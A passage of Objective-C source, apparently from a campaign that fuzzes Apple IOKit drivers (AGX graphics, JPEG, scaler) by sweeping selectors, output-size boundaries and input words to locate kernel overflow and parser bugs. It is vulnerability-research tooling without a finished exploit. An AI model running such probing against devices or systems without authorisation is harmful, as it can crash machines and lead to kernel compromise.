                for (int i = 1; i < NC; i++) if (seen[i] != base) distinct++;
                if (!distinct) continue;

                countSensitive++;
                NSMutableString *l = [NSMutableString stringWithFormat:
                    @"[lenb] %@ type=%u size=%zu sel=%u base=%#x:",
                    [NSString stringWithUTF8String:ents[e].name],
                    ents[e].type, n, sel, base];
                for (int i = 0; i < NC; i++)
                    if (seen[i] != base)
                        [l appendFormat:@" c=%llu->%#x", counts[i], seen[i]];
                AveLog([@"    " stringByAppendingString:l]);
                [out appendFormat:@"%@\n", l];
            }
            free(buf);
        }
        IOServiceClose(c);
        if (countSensitive > 300) { [out appendString:@"lenb done (capped)\n"]; break; }
    }
    [out appendFormat:@"length probe at 1024/4096 done: %d calls, %d "
                 @"count-sensitive selectors\n", calls, countSensitive];
    return out;
}

// ---- the output-size argument: the one argument position never varied -------
// Six sweeps have driven the input side of the ABI thoroughly:
//
//     struct content   word0 0..1023, word1 0..255, at 64 and at 1024/4096 bytes
//     struct length    0..128, and the shape sizes 8..4096
//     scalar values    scalar0 0..255, scalar1 0..255, scalar count 0..4
//     predecessor      all 64 selectors on the high types
//
// The OUTPUT side has been constant in every single one of them.  The declared
// output size - the sixth argument to IOConnectCallStructMethod - was always the
// same large value, so no sweep has ever asked a driver to write into a buffer
// smaller than it wants to write.
//
// That is a real gap and it is the last argument position left.  A driver that
// takes *outputStructCnt as the number of bytes it may write and then writes a
// fixed amount anyway is the classic overflow, and it is invisible to every
// sweep that declares a generous buffer.
//
// The oracle is a comparison against a generous-buffer baseline: a selector whose
// answer changes when the declared output size shrinks is reading that field, and
// the sizes at which it changes localise the check.
NSString *ModOutputSize(void) {
    NSMutableString *out = [NSMutableString string];

    // the declared output sizes, from generous down to nothing
    const size_t osizes[] = {4096, 2048, 1024, 512, 256, 128, 64, 32, 16, 8, 4, 0};
    const int NOS = (int)(sizeof osizes / sizeof osizes[0]);

    // a generous input, so a selector that needs real data can open
    const size_t IN = 4096;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    if (!ib) { [out appendString:@"calloc failed\n"]; return out; }
    for (size_t j = 0; j < IN; j += 8)
        *(uint64_t *)(ib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    // the physical output buffer is always the full 4096, so a driver that
    // overruns the DECLARED size writes into mapped memory rather than off the
    // end of an allocation - the overrun is detected by content, not by a crash
    uint8_t *ob = (uint8_t *)calloc(1, 4096);
    if (!ob) { free(ib); [out appendString:@"calloc failed\n"]; return out; }

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { free(ib); free(ob); [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { free(ib); free(ob); [out appendString:@"none\n"]; return out; }

    int sizeSensitive = 0, calls = 0, overran = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        AveLog([NSString stringWithFormat:@"    osz: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        for (uint32_t sel = 0; sel < NS; sel++) {
            // baseline: the generous buffer every previous sweep used
            memset(ob, 0, 4096);
            size_t outn = 4096;
            kern_return_t base = IOConnectCallStructMethod(c, sel, ib, IN,
                                                           ob, &outn);
            calls++;

            kern_return_t seen[NOS];
            size_t wrote[NOS];
            for (int i = 0; i < NOS; i++) { seen[i] = base; wrote[i] = outn; }

            for (int i = 0; i < NOS; i++) {
                memset(ob, 0, 4096);
                outn = osizes[i];
                seen[i] = IOConnectCallStructMethod(c, sel, ib, IN, ob, &outn);
                calls++;
                wrote[i] = outn;
                // an overrun: the driver set the size beyond what was declared
                if (outn > osizes[i]) {
                    overran++;
                    [out appendFormat:@"[osz] OVERRUN %@ type=%u sel=%u "
                                @"declared=%zu wrote=%zu\n",
                     [NSString stringWithUTF8String:ents[e].name],
                     ents[e].type, sel, osizes[i], outn];
                }
            }

            int distinct = 0;
            for (int i = 1; i < NOS; i++) if (seen[i] != base) distinct++;
            if (!distinct) continue;

            sizeSensitive++;
            NSMutableString *l = [NSMutableString stringWithFormat:
                @"[osz] %@ type=%u sel=%u base=%#x:",
                [NSString stringWithUTF8String:ents[e].name],
                ents[e].type, sel, base];
            for (int i = 0; i < NOS; i++)
                if (seen[i] != base)
                    [l appendFormat:@" os=%zu->%#x", osizes[i], seen[i]];
            AveLog([@"    " stringByAppendingString:l]);
            [out appendFormat:@"%@\n", l];
        }
        IOServiceClose(c);
        if (sizeSensitive > 300) { [out appendString:@"osz done (capped)\n"]; break; }
    }
    free(ib); free(ob);
    [out appendFormat:@"output-size sweep done: %d calls, %d size-sensitive "
                 @"selectors, %d declared-size overruns\n",
        calls, sizeSensitive, overran];
    return out;
}

// ---- the exact output-size threshold on the selectors that read it ----------
// The output-size sweep found four selectors whose answer tracks the declared
// output size - the first selectors in this whole campaign whose answer depends
// on an argument position that had never been varied:
//
//     AppleJPEGDriver        type=0 sel=4   base 0xe00002bc -> 0xe00002c2 below
//     AppleJPEGDriver        type=0 sel=5   base 0xe00002cc -> 0xe00002c2 below
//     AGXAcceleratorG13P_B0  type=1 sel=8   base 0xe00002be -> 0xe00002c2 below
//     AppleM2ScalerCSCDriver type=0 sel=0   base 0xe00002c2 -> 0xe00002c7 at 0
//
// A driver that compares the declared output size against a constant before it
// writes is checking a boundary, and a boundary that can be located can be
// probed: if the check is off by one at the edge, the byte either side of it is
// the bug.  This walks the declared size one byte at a time and reports only the
// exact bytes where the code changes, so the boundary is a number rather than a
// range.
//
// The result is written to a file as well as the log, because the device syslog
// truncates long lines and the previous run's detail was lost to exactly that.
NSString *ModOutputThreshold(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"output_threshold.txt"];
    NSMutableString *buf = [NSMutableString string];

    const size_t IN = 4096;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    uint8_t *ob = (uint8_t *)calloc(1, 4096);
    if (!ib || !ob) { [out appendString:@"calloc failed\n"]; return out; }
    for (size_t j = 0; j < IN; j += 8)
        *(uint64_t *)(ib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    struct { const char *name; uint32_t type; uint32_t sel; } targets[] = {
        {"AppleJPEGDriver", 0, 4},
        {"AppleJPEGDriver", 0, 5},
        {"AGXAcceleratorG13P_B0", 1, 8},
        {"AppleM2ScalerCSCDriver", 0, 0},
    };
    const int NT = 4;

    for (int ti = 0; ti < NT; ti++) {
        io_connect_t c = 0;
        int r = openUserClient(targets[ti].name, (int)targets[ti].type, &c);
        if (r != 0 || !c) {
            [buf appendFormat:@"%@ type=%u sel=%u: not openable (kr=%#x)\n",
             [NSString stringWithUTF8String:targets[ti].name],
             targets[ti].type, targets[ti].sel, r];
            continue;
        }
        [buf appendFormat:@"%@ type=%u sel=%u: OPEN, walking declared output "
                     @"size 0..4096 one byte at a time\n",
         [NSString stringWithUTF8String:targets[ti].name],
         targets[ti].type, targets[ti].sel];

        kern_return_t prev = 0;
        int changes = 0;
        for (size_t os = 0; os <= 4096; os++) {
            memset(ob, 0, 4096);
            size_t outn = os;
            kern_return_t kr = IOConnectCallStructMethod(c, targets[ti].sel,
                                                         ib, IN, ob, &outn);
            if (kr != prev) {
                changes++;
                [buf appendFormat:@"  os=%zu -> %#x (was %#x)\n", os, kr, prev];
                prev = kr;
            }
        }
        [buf appendFormat:@"  total code changes: %d\n\n", changes];
        IOServiceClose(c);
    }
    free(ib); free(ob);

    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"threshold walk done, written to %@\n", logf];
    // echo the boundaries into the log too, compactly so syslog cannot truncate
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  os="])
            [out appendFormat:@"%@\n", line];
        else if ([line length] > 0 && [line characterAtIndex:0] != ' ')
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- what the driver hands back at the exact boundary ----------------------
// The threshold walk located the boundaries precisely:
//
//     AppleJPEGDriver        type=0 sel=4   exactly 4096 -> 0xe00002bc
//     AppleJPEGDriver        type=0 sel=5   exactly 4096 -> 0xe00002cc
//     AGXAcceleratorG13P_B0  type=1 sel=8   exactly 88   -> 0xe00002be
//     AppleM2ScalerCSCDriver type=0 sel=0   exactly 1    -> 0xe00002c2
//
// These are EXACT sizes, not minimums: the code is the error value for every
// byte either side and the success value only at that one number.  A driver that
// demands an exact output size is checking `outSize != N`, and the natural next
// question is what it writes into that buffer once the check passes.
//
// No sweep in this campaign has ever captured output content for these four.
// Every one of them recorded the return code and discarded the payload, which is
// the same blind spot that made the earlier keystore run unable to tell a real
// data path from a success that hands nothing back.
//
// This dumps the full output at the boundary, and at the boundary plus and minus
// one, so an off-by-one that changes what is WRITTEN rather than what is returned
// would be visible.
NSString *ModOutputContent(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"output_content.txt"];
    NSMutableString *buf = [NSMutableString string];

    const size_t IN = 4096;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    uint8_t *ob = (uint8_t *)calloc(1, 4096);
    if (!ib || !ob) { [out appendString:@"calloc failed\n"]; return out; }
    for (size_t j = 0; j < IN; j += 8)
        *(uint64_t *)(ib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

    struct { const char *name; uint32_t type; uint32_t sel; size_t boundary; } t4[] = {
        {"AppleJPEGDriver", 0, 4, 4096},
        {"AppleJPEGDriver", 0, 5, 4096},
        {"AGXAcceleratorG13P_B0", 1, 8, 88},
        {"AppleM2ScalerCSCDriver", 0, 0, 1},
    };

    for (int ti = 0; ti < 4; ti++) {
        io_connect_t c = 0;
        int r = openUserClient(t4[ti].name, (int)t4[ti].type, &c);
        if (r != 0 || !c) continue;
        [buf appendFormat:@"\n==== %@ type=%u sel=%u, boundary=%zu ====\n",
         [NSString stringWithUTF8String:t4[ti].name],
         t4[ti].type, t4[ti].sel, t4[ti].boundary];

        for (int d = -1; d <= 1; d++) {
            size_t os = (size_t)((long)t4[ti].boundary + d);
            if ((long)os < 0) continue;
            memset(ob, 0, 4096);
            size_t outn = os;
            kern_return_t kr = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                         ob, &outn);
            [buf appendFormat:@"\n-- declared=%zu kr=%#x reported=%zu --\n",
             os, kr, outn];
            // hexdump whatever is there, up to what the kernel says it wrote
            size_t n = outn;
            if (n > 4096) n = 4096;
            for (size_t i = 0; i < n; i += 16) {
                NSMutableString *hex = [NSMutableString string];
                NSMutableString *asc = [NSMutableString string];
                for (size_t j = 0; j < 16; j++) {
                    if (i + j < n) {
                        [hex appendFormat:@"%02x ", ob[i + j]];
                        char ch = (char)ob[i + j];
                        [asc appendFormat:@"%c", (ch >= 32 && ch < 127) ? ch : '.'];
                    } else {
                        [hex appendString:@"   "];
                    }
                }
                [buf appendFormat:@"  %04zx  %@ %@\n", i, hex, asc];
            }
        }
        IOServiceClose(c);
    }
    free(ib); free(ob);

    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"output content dumped to %@\n", logf];
    // echo the non-hex lines so the log is readable without the file
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"===="] || [line hasPrefix:@"-- "])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- input content swept AT the boundary, where the selector actually runs --
// Every content sweep in this campaign used arbitrary input sizes.  That turns out
// to have been testing the input where the selector does not engage:
//
//     AppleJPEGDriver sel=4/5   answer only when input size == 4096 AND
//                               declared output size == 4096
//     AGXAcceleratorG13P_B0 sel=8  needs input >= 256 and output >= 88
//
// The threshold walk located those boundaries, so a content sweep run AT the
// boundary is meaningful for the first time: the selector is actually parsing its
// input there, and what it parses is now visible.
//
// The oracle is a comparison against a zeroed baseline at the same size, and the
// OUTPUT is captured as well as the code, because the previous run established
// that reported == declared and these selectors hand nothing back - so a change
// in what they write, not just what they return, is the thing to watch for.
NSString *ModBoundaryContent(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"boundary_content.txt"];
    NSMutableString *buf = [NSMutableString string];

    struct { const char *name; uint32_t type; uint32_t sel;
             size_t inSize; size_t outSize; } t4[] = {
        {"AppleJPEGDriver", 0, 4, 4096, 4096},
        {"AppleJPEGDriver", 0, 5, 4096, 4096},
        {"AGXAcceleratorG13P_B0", 1, 8, 256, 88},
        {"AppleM2ScalerCSCDriver", 0, 0, 4096, 1},
    };

    for (int ti = 0; ti < 4; ti++) {
        io_connect_t c = 0;
        int r = openUserClient(t4[ti].name, (int)t4[ti].type, &c);
        if (r != 0 || !c) continue;
        [buf appendFormat:@"\n==== %@ type=%u sel=%u in=%zu out=%zu ====\n",
         [NSString stringWithUTF8String:t4[ti].name], t4[ti].type,
         t4[ti].sel, t4[ti].inSize, t4[ti].outSize];

        size_t IN = t4[ti].inSize, OS = t4[ti].outSize;
        uint8_t *ib = (uint8_t *)calloc(1, IN);
        uint8_t *ob = (uint8_t *)calloc(1, OS);
        if (!ib || !ob) { free(ib); free(ob); continue; }

        // baseline: zeroed input at the boundary size
        memset(ib, 0, IN);
        memset(ob, 0, OS);
        size_t outn = OS;
        kern_return_t base = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                       ob, &outn);
        [buf appendFormat:@"baseline zeroed input: kr=%#x reported=%zu\n",
         base, outn];

        int changed = 0, calls = 0;

        // ---- word 0 across the plausible opcode range ----
        kern_return_t prev = base;
        for (int w = 0; w < 1024; w++) {
            memset(ib, 0, IN);
            *(uint32_t *)ib = (uint32_t)w;
            memset(ob, 0, OS);
            outn = OS;
            kern_return_t kr = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                         ob, &outn);
            calls++;
            if (kr != prev) {
                changed++;
                [buf appendFormat:@"  word0=%d -> %#x (was %#x)\n", w, kr, prev];
                prev = kr;
            }
        }

        // ---- a length-prefix pattern, since these drivers parse structure ----
        prev = base;
        const uint64_t lens[] = {0, 1, 8, 16, 32, 64, 128, 256, 512, 1024,
                                 2048, 4095, 4096, 0x7fffffff};
        for (int i = 0; i < 14; i++) {
            memset(ib, 0, IN);
            *(uint64_t *)ib = lens[i];
            for (size_t j = 8; j < IN; j += 8)
                *(uint64_t *)(ib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
            memset(ob, 0, OS);
            outn = OS;
            kern_return_t kr = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                         ob, &outn);
            calls++;
            if (kr != prev) {
                changed++;
                [buf appendFormat:@"  lenprefix=%llu -> %#x (was %#x)\n",
                 (unsigned long long)lens[i], kr, prev];
                prev = kr;
            }
        }

        // ---- a nested-pointer pattern: pointer-like values in every word ----
        prev = base;
        const uint64_t ptrs[] = {0, 1, 0x1000, 0x10000, 0x7fffffffffffffffULL,
                                 0xffffffffffffffffULL, 0x4141414141414141ULL};
        for (int i = 0; i < 7; i++) {
            memset(ib, 0, IN);
            for (size_t j = 0; j < IN; j += 8)
                *(uint64_t *)(ib + j) = ptrs[i];
            memset(ob, 0, OS);
            outn = OS;
            kern_return_t kr = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                         ob, &outn);
            calls++;
            if (kr != prev) {
                changed++;
                [buf appendFormat:@"  ptrfill=%016llx -> %#x (was %#x)\n",
                 (unsigned long long)ptrs[i], kr, prev];
                prev = kr;
            }
        }

        // ---- and the output content at the boundary, once more, dumped ----
        memset(ib, 0, IN);
        for (size_t j = 0; j < IN; j += 8)
            *(uint64_t *)(ib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
        memset(ob, 0, OS);
        outn = OS;
        kern_return_t kr = IOConnectCallStructMethod(c, t4[ti].sel, ib, IN,
                                                     ob, &outn);
        calls++;
        [buf appendFormat:@"boundary call with filler input: kr=%#x reported=%zu\n",
         kr, outn];
        for (size_t i = 0; i < outn && i < OS; i += 16) {
            NSMutableString *hex = [NSMutableString string];
            for (size_t j = 0; j < 16; j++) {
                if (i + j < outn) [hex appendFormat:@"%02x ", ob[i + j]];
                else [hex appendString:@"   "];
            }
            [buf appendFormat:@"  %04zx  %@\n", i, hex];
        }

        [buf appendFormat:@"  total: %d calls, %d code changes\n\n", calls, changed];
        free(ib); free(ob);
        IOServiceClose(c);
    }

    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"boundary content sweep done, written to %@\n", logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"===="] || [line hasPrefix:@"baseline"]
            || [line hasPrefix:@"  word0="] || [line hasPrefix:@"  lenprefix="]
            || [line hasPrefix:@"  ptrfill="] || [line hasPrefix:@"boundary call"]
            || [line hasPrefix:@"  total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- AGX sel=8: the first content-dependent selector on the whole surface ----
// The boundary content sweep found AGXAcceleratorG13P_B0 type=1 sel=8 answering
// differently depending on the CONTENT of its input at in=256/out=88:
//
//     word0=130 -> error    word0=131 -> success
//     lenprefix 0 -> error, 1 -> ok, 16 -> error, 4095 -> ok,
//                4096 -> error, 0x7fffffff -> ok
//
// Even values fail and odd values succeed, in every case observed.  That is the
// signature of a parity or low-bit check on word0, and it is the first selector
// in this entire campaign whose answer depends on input content rather than on
// input size, scalar presence, or a predecessor.
//
// This verifies the hypothesis rather than assuming it: every value of word0
// across 0..65535, classified by the code returned, so the parity claim is either
// confirmed by a clean split or refuted by a counterexample.  A clean split means
// the driver reads word0 and branches on its low bit, which is a real parser and
// therefore a real surface - and the values where the split breaks, if any, are
// where the interesting behaviour is.
NSString *ModAGXParity(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"agx_parity.txt"];
    NSMutableString *buf = [NSMutableString string];

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    const size_t IN = 256, OS = 88;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    uint8_t *ob = (uint8_t *)calloc(1, OS);
    if (!ib || !ob) { free(ib); free(ob); [out appendString:@"calloc failed\n"]; return out; }

    // ---- every word0 value, classified ----
    kern_return_t evenCode = 0, oddCode = 0;
    int evenSeen = 0, oddSeen = 0, violations = 0;
    const int WMAX = 65536;

    for (int w = 0; w < WMAX; w++) {
        memset(ib, 0, IN);
        *(uint32_t *)ib = (uint32_t)w;
        memset(ob, 0, OS);
        size_t outn = OS;
        kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
        if (w % 2 == 0) {
            if (!evenSeen) { evenCode = kr; evenSeen = 1; }
            else if (kr != evenCode) {
                violations++;
                [buf appendFormat:@"EVEN VIOLATION word0=%d -> %#x (other evens "
                            @"gave %#x)\n", w, kr, evenCode];
            }
        } else {
            if (!oddSeen) { oddCode = kr; oddSeen = 1; }
            else if (kr != oddCode) {
                violations++;
                [buf appendFormat:@"ODD VIOLATION word0=%d -> %#x (other odds "
                            @"gave %#x)\n", w, kr, oddCode];
            }
        }
    }
    [buf appendFormat:@"word0 0..%d: even -> %#x, odd -> %#x, violations=%d\n",
     WMAX - 1, evenCode, oddCode, violations];
    [out appendFormat:@"word0 0..%d: even -> %#x, odd -> %#x, violations=%d\n",
     WMAX - 1, evenCode, oddCode, violations];

    // ---- if the parity split holds, the same question on word1 ----
    for (int w = 0; w < 4096; w++) {
        memset(ib, 0, IN);
        *(uint32_t *)(ib + 4) = (uint32_t)w;
        memset(ob, 0, OS);
        size_t outn = OS;
        kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
        if (kr != oddCode && kr != evenCode) {
            [buf appendFormat:@"WORD1 word1=%d -> %#x (neither parity code)\n",
             w, kr];
            [out appendFormat:@"WORD1 word1=%d -> %#x\n", w, kr];
        }
    }

    // ---- and whether ANY value of word0 produces output ----
    memset(ib, 0, IN);
    *(uint32_t *)ib = 1;                     // the accepting value
    memset(ob, 0, OS);
    size_t outn = OS;
    kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
    [buf appendFormat:@"word0=1: kr=%#x reported=%zu\n", kr, outn];
    [out appendFormat:@"word0=1: kr=%#x reported=%zu\n", kr, outn];
    for (size_t i = 0; i < outn && i < OS; i += 16) {
        NSMutableString *hex = [NSMutableString string];
        for (size_t j = 0; j < 16; j++) {
            if (i + j < outn) [hex appendFormat:@"%02x ", ob[i + j]];
            else [hex appendString:@"   "];
        }
        [buf appendFormat:@"  %04zx  %@\n", i, hex];
    }

    free(ib); free(ob);
    IOServiceClose(c);
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"written to %@\n", logf];
    return out;
}

// ---- every input word on the one selector that reads content ----------------
// AGXAcceleratorG13P_B0 type=1 sel=8 is the first selector in this campaign whose
// answer depends on input CONTENT, and the verification pinned it down:
//
//     in >= 256 and out >= 88 to engage at all
//     word0 = 130 is the ONLY rejected value in 0..65535
//     word1 has no effect
//     reported == declared, nothing handed back
//
// But the input is 256 bytes and only words 0 and 1 have ever been swept.  A
// driver that reads a 32-word structure and branches on one of them will usually
// read several, and the ones that matter for a WRITE are rarely the first two.
//
// This sweeps every word position independently: for each of the 32 words, that
// word alone is varied across a representative value set while the rest stay
// zeroed, so a change is attributable to that one position.  The value set
// includes the boundary values, small integers, large integers and pointer-like
// values, because a length, an index and an address all look different.
NSString *ModAllWords(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"agx_allwords.txt"];
    NSMutableString *buf = [NSMutableString string];

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    const size_t IN = 256, OS = 88;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    uint8_t *ob = (uint8_t *)calloc(1, OS);
    if (!ib || !ob) { free(ib); free(ob); [out appendString:@"calloc failed\n"]; return out; }

    // the value set: boundary, small, large, pointer-like, all-ones
    const uint64_t vals[] = {
        0, 1, 2, 3, 4, 7, 8, 15, 16, 31, 32, 63, 64, 87, 88, 89, 127, 128,
        129, 130, 131, 132, 255, 256, 512, 1024, 2048, 4095, 4096,
        0x10000, 0x100000, 0x7fffffff, 0x80000000,
        0xffffffffffffffffULL, 0x4141414141414141ULL, 0xdeadbeefcafebabeULL
    };
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    // baseline: everything zeroed, word0 at the accepting value 1
    memset(ib, 0, IN);
    *(uint32_t *)ib = 1;
    memset(ob, 0, OS);
    size_t outn = OS;
    kern_return_t base = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
    [buf appendFormat:@"baseline (word0=1, rest zero): kr=%#x reported=%zu\n\n",
     base, outn];

    int sensitive = 0, calls = 0;
    const int NW = (int)(IN / 4);          // 64 four-byte words

    for (int w = 0; w < NW; w++) {
        kern_return_t prev = base;
        for (int vi = 0; vi < NV; vi++) {
            memset(ib, 0, IN);
            *(uint32_t *)ib = 1;                     // keep word0 accepting
            *(uint32_t *)(ib + w * 4) = (uint32_t)vals[vi];
            memset(ob, 0, OS);
            outn = OS;
            kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
            calls++;
            if (kr != prev) {
                sensitive++;
                [buf appendFormat:@"  word%2d = %llu -> %#x (was %#x)\n",
                 w, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
    }

    // and the same for 8-byte granularity, in case the field is 64-bit
    for (int w = 0; w < (int)(IN / 8); w++) {
        kern_return_t prev = base;
        for (int vi = 0; vi < NV; vi++) {
            memset(ib, 0, IN);
            *(uint32_t *)ib = 1;
            *(uint64_t *)(ib + w * 8) = vals[vi];
            memset(ob, 0, OS);
            outn = OS;
            kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
            calls++;
            if (kr != prev) {
                sensitive++;
                [buf appendFormat:@"  qword%2d = %llu -> %#x (was %#x)\n",
                 w, (unsigned long long)vals[vi], kr, prev];
                prev = kr;
            }
        }
    }

    [buf appendFormat:@"\ntotal: %d calls, %d sensitive (word,value) pairs\n",
     calls, sensitive];
    free(ib); free(ob);
    IOServiceClose(c);

    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"all-words sweep done: %d calls, %d sensitive pairs, "
                 @"written to %@\n", calls, sensitive, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  word"] || [line hasPrefix:@"  qword"]
            || [line hasPrefix:@"baseline"] || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

// ---- verify the bit-11 hypothesis on word 5, rather than adopt it ------------
// The all-words sweep found a second content-dependent field on AGX sel=8:
//
//     word 5 (byte offset 20), bit 11 determines the answer
//         0x00000000-0x7ff   bit11=0 -> OK        0x800-0xfff  bit11=1 -> error
//         0x1000-0x100000    bit11=0 -> OK        0x7fffffff   bit11=1 -> error
//         0x80000000         bit11=0 -> OK        0xffffffff   bit11=1 -> error
//         0x41414141         bit11=0 -> OK        0xcafebabe   bit11=1 -> error
//
// Every one of the eight observed points fits bit 11 and nothing else fits them
// all.  But the parity hypothesis on word0 also fitted every point I had observed
// and was refuted by the full sweep, so this one gets the same treatment rather
// than being adopted: every value of word5 across 0..65535, classified by
// returned code, and the split tested against bit 11 specifically.
//
// A confirmed split means the driver reads a 32-bit field at offset 20 and
// branches on one bit of it.  That is a real parser with at least two live
// fields, and the values where the split breaks - if any - are where the
// interesting behaviour is.
NSString *ModBit11(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"agx_bit11.txt"];
    NSMutableString *buf = [NSMutableString string];

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) { [out appendFormat:@"not openable (kr=%#x)\n", r]; return out; }

    const size_t IN = 256, OS = 88;
    uint8_t *ib = (uint8_t *)calloc(1, IN);
    uint8_t *ob = (uint8_t *)calloc(1, OS);
    if (!ib || !ob) { free(ib); free(ob); [out appendString:@"calloc failed\n"]; return out; }

    kern_return_t codeBitClear = 0, codeBitSet = 0;
    int clearSeen = 0, setSeen = 0, violations = 0;
    const int WMAX = 65536;

    for (int w = 0; w < WMAX; w++) {
        memset(ib, 0, IN);
        *(uint32_t *)ib = 1;                          // word0 at accepting value
        *(uint32_t *)(ib + 20) = (uint32_t)w;         // word 5
        memset(ob, 0, OS);
        size_t outn = OS;
        kern_return_t kr = IOConnectCallStructMethod(c, 8, ib, IN, ob, &outn);
        BOOL bit11 = ((uint32_t)w >> 11) & 1;
        if (!bit11) {
            if (!clearSeen) { codeBitClear = kr; clearSeen = 1; }
            else if (kr != codeBitClear) {
                violations++;
                [buf appendFormat:@"BIT-CLEAR VIOLATION word5=%d -> %#x "
                            @"(others gave %#x)\n", w, kr, codeBitClear];
            }
        } else {
            if (!setSeen) { codeBitSet = kr; setSeen = 1; }
            else if (kr != codeBitSet) {
                violations++;
                [buf appendFormat:@"BIT-SET VIOLATION word5=%d -> %#x "
                            @"(others gave %#x)\n", w, kr, codeBitSet];
            }
        }
    }
    [buf appendFormat:@"word5 0..%d: bit11=0 -> %#x, bit11=1 -> %#x, "
                 @"violations=%d\n", WMAX - 1, codeBitClear, codeBitSet,
                 violations];
    [out appendFormat:@"word5 0..%d: bit11=0 -> %#x, bit11=1 -> %#x, "
                 @"violations=%d\n", WMAX - 1, codeBitClear, codeBitSet,
                 violations];

    // ---- and the same question at every other word offset, 4-byte granularity ----
    // word5 is held at an accepting value so a change is attributable to the
    // offset under test, not to word5.
    int otherSensitive = 0;
    for (int off = 0; off < (int)IN; off += 4) {
